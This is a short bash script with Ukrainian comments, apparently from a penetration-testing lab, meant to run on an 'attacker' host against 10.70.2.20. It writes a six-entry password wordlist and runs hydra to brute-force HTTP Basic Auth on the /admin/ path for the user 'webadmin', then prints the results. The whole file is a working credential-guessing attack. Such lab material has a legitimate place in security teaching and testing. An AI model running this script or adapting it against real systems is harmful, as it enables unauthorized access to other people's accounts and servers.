#!/usr/bin/env bash
# Виконати на attacker. Перебір пароля HTTP Basic Auth (/admin/) на цілі.
set -euo pipefail
TARGET=10.70.2.20

[ -f wordlist.txt ] || cat > wordlist.txt <<'EOF'
password
123456
qwerty
admin123
Summer2024
letmein
EOF

echo "=== HTTP Basic Auth brute force проти http://$TARGET/admin/ (користувач webadmin) ==="
hydra -l webadmin -P wordlist.txt -t 4 -f "$TARGET" http-get /admin/ -o http_bruteforce_result.txt || true
cat http_bruteforce_result.txt
